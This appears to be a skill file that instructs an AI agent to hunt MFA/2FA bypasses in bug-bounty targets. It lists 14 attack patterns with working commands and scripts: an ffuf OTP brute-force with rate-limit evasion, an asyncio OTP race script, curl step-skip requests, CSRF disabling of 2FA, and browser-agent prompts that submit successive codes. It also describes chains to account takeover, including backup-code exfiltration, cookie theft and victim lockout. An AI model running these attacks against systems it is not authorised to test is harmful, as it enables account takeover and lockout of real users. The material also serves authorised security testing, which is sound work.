---
name: hunt-mfa-bypass
sources: github
description: "Hunt MFA / 2FA bypass — 14 patterns: MFA not enforced on sensitive endpoints, step-skip via direct post-login URL, token replay, rate-limit OTP brute force, race condition on OTP validation, recovery-code dump via /api/me, backup factor downgrade, 000000/null bypass, cross-account OTP reuse, OTP in response, CSRF on 2FA disable, 2FA cleared on password change, response manipulation replay, batch API OTP bypass. Chain: cookie theft + password oracle + no step-up = ATO. Detection: trace auth flow in Burp, check MFA gating, OTP entropy and rate limit. Use when hunting auth bypass, MFA flows, chaining toward ATO."
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


## 19. MFA / 2FA BYPASS
> Growing bug class — 7 distinct patterns. Pays High/Critical when it enables ATO without prior session.

### Pattern 1: No Rate Limit on OTP
```bash
# Test with ffuf — all 1M 6-digit codes
ffuf -u "https://target.com/api/verify-otp" \
  -X POST -H "Content-Type: application/json" \
  -H "Cookie: session=YOUR_SESSION" \
  -d '{"otp":"FUZZ"}' \
  -w <(seq -w 000000 999999) \
  -fc 400,429 -t 5
# -t 5 (slow down) — aggressive rates get 429 or ban
```

### Pattern 2: OTP Not Invalidated After Use
```
1. Login → receive OTP "123456" → enter it → success
2. Logout → login again with same credentials
3. Try OTP "123456" again
4. If accepted → OTP never invalidated = ATO (attacker sniffs OTP once, reuses forever)
```

### Pattern 3: Response Manipulation
```
1. Enter wrong OTP → capture response in Burp
2. Change {"success":false} → {"success":true} (or 401 → 200)
3. Forward → if app proceeds → client-side only MFA check
```

### Pattern 4: Skip MFA Step (Workflow Bypass)
```bash
# After entering password, app sets a "pre-mfa" cookie → redirects to /mfa
# Test: skip /mfa entirely, access /dashboard directly with pre-mfa cookie
# If app grants access without MFA = auth flow bypass = Critical
curl -s -b "session=PRE_MFA_SESSION" https://target.com/dashboard
```

### Pattern 5: Race on MFA Verification
```python
import asyncio, aiohttp

async def verify(session, otp):
    async with session.post("https://target.com/api/mfa/verify",
                            json={"otp": otp}) as r:
        return r.status, await r.text()

async def race():
    cookies = {"session": "YOUR_SESSION"}
    async with aiohttp.ClientSession(cookies=cookies) as s:
        # Send same OTP simultaneously from two browsers
        results = await asyncio.gather(verify(s, "123456"), verify(s, "123456"))
        print(results)
asyncio.run(race())
```

### Pattern 6: Backup Code Brute Force
```
Backup codes: typically 8 alphanumeric = 36^8 = ~2.8T (too large)
BUT: check if backup codes are only 6-8 digits = 1-10M range = feasible with no rate limit
Also test: can backup codes be reused after exhaustion? Some apps regenerate predictably.
```

### Pattern 7: "Remember This Device" Trust Escalation
```
1. Complete MFA once on Device A (attacker's browser)
2. Capture the "remember device" cookie
3. Present that cookie from a new IP/browser
4. If MFA skipped = device trust not bound to IP/UA = ATO from any location
```

### Pattern 8: 000000 / Null / Empty OTP Bypass
```
Test these edge-case OTP values:
- code=000000
- code=null
- code= (empty)
- code=0
Some implementations treat uninitialized OTP state as "000000" or "null" string.
```

### Pattern 9: Cross-Account OTP Reuse
```
1. Account A (attacker) requests OTP code → receives "382923"
2. Account B (victim) requests OTP code → attacker submits A's OTP "382923" with B's user ID
3. If the server validates OTP against *any* pending session instead of binding OTP to user →
   attacker uses their own OTP to bypass victim's 2FA
```

### Pattern 10: OTP Leaked in API Response
```
POST /api/request-otp HTTP/1.1
{"email":"victim@target.com"}

Response:
{"email":"victim@target.com","code":"382923","expires_in":300}
```
Always check the response body of OTP-request endpoints.

### Pattern 11: CSRF on 2FA Disable
```
1. Create two accounts on target
2. Login to attacker account → capture the disable-2FA request
3. Generate a CSRF PoC HTML page from that request
4. Login to victim account and open the CSRF page
5. If 2FA is disabled via CSRF → victim loses MFA protection
```

### Pattern 12: 2FA Disabled on Password Change / Email Change
```
Test: change password → check if 2FA is still enabled
Test: change email → check if 2FA is still enabled
Some apps reset security settings on credential changes as a safety measure,
which can be abused by an attacker who already has password-only access.
```

### Pattern 13: Response Replay (Capture + Reuse)
```
1. Login with correct OTP → intercept the success response (e.g. 200 + {"success":true})
2. Logout → login again → enter wrong OTP → intercept response
3. Replace the failed response with the captured success response
4. If the client-side accepts the replayed response → 2FA bypassed
```

### Pattern 14: Batch API OTP Bypass
```
POST /api/verify-otp HTTP/1.1
Content-Type: application/json

[
  {"otp":"000000"},
  {"otp":"111111"},
  {"otp":"222222"},
  ...
]
```
Send the OTP parameter as an array — some batch-processors accept any one valid value.

### MFA Chain Escalation
```
Rate limit bypass + no lockout = ATO (Critical)
Response manipulation = client-side only check = Critical
Skip MFA step = auth flow bypass = Critical
OTP reuse = persistent session hijack = High
```

---

## Browser-Use Automation

MFA/2FA flows are inherently browser-based with redirect chains, cookie management, and JavaScript-rendered challenges. Use the headed browser:

### Test MFA step-skip
```bash
openswarm-browser \
  "Log in to https://target.com with password-only at /login. After login, \
   try to navigate directly to /dashboard or /settings instead of /mfa/verify. \
   Report if the post-login page loads without completing MFA."
```

### Test OTP brute-force (with browser cookies)
```bash
openswarm-browser \
  "Navigate to https://target.com/mfa/verify. Submit OTP code 000000, \
   then 000001, then 000002. Report if there is any rate limiting after \
   multiple failed attempts."
```

### Test backup code usage
```bash
openswarm-browser \
  "Log in to https://target.com with password. On the MFA challenge page, \
   use a backup/recovery code instead of a time-based OTP. \
   Report if backup codes are accepted without prior setup."
```

### Test MFA not enforced on sensitive endpoints
```bash
openswarm-browser \
  "Log in to https://target.com with password (no MFA). Try changing email \
   at /settings/email, changing password at /settings/password, and \
   deleting account at /settings/delete. Report which actions succeed \
   without MFA re-verification."
```

> **Note:** The headed browser runs on `DISPLAY=:0`. For headless execution, set `DISPLAY=:99` or use Xvfb.

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (URL, parameters, request/response, payload) to the subagent.
2. The subagent must independently reproduce the PoC — not just restate the hypothesis.
3. **Always use headed browser for MFA bypass validation** — MFA flows involve complex redirect chains, cookie state, and JavaScript challenges that server-side testing alone cannot fully validate.
4. If blind/OOB is required, the subagent must start an interactsh listener and demonstrate out-of-band callback before the finding is logged.
5. Only after validation succeeds, capture evidence (browser screenshots of each step), assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

## Related Skills & Chains

- **`hunt-ato`** — MFA bypass is a primitive; ATO is the destination. Chain primitive: cookie theft (via XSS or session-fixation) + password oracle (login response timing/length diff reveals valid passwords without lockout) + no MFA step-up on password-change endpoint = persistent ATO without ever facing the OTP challenge → password rotated, attacker locks victim out.
- **`hunt-race-condition`** — Pattern 5 (OTP race) lives in race-condition territory; load both skills together. Chain primitive: same 6-digit OTP submitted via 20 parallel HTTP/2 streams (single-packet Turbo Intruder attack) before the server marks it used → 1 success + 19 "already-used" → race window confirmed → attacker doesn't need to brute, just guesses once and parallelizes → ATO.
- **`hunt-auth-bypass`** — MFA-step-skip is auth-flow bypass at the workflow layer. Chain primitive: pre-MFA cookie issued after password step + direct navigation to `/dashboard` skipping `/mfa` route + server only middleware-gates `/mfa` not `/dashboard` = full post-auth access from password-only state → MFA never enforced because the route gate was misplaced.
- **`hunt-misc`** — Recovery-code dump via `/api/me` is a misc-class info disclosure that becomes Critical when chained. Chain primitive: `/api/me` returns full user object including `backup_codes` array (plaintext, never rotated) → attacker with any read-IDOR or XSS exfils backup codes → uses one backup code → MFA satisfied → ATO without OTP knowledge.
- **`security-arsenal`** — Pull the OTP-brute-force payload section (000000-999999 wordlist generator, ffuf rate-limit-evasion patterns with `-t 5 -p 0.5-2`, distributed-IP rotation via proxychains) and the JWT-token-replay table when "MFA satisfied" claim lives in a JWT claim that can be forged.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an MFA bypass that only works when the attacker already has the password. Standalone MFA bypass is High; chained-with-password-oracle is Critical; chained-with-cookie-theft-only is Critical. The chain question separates the two.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


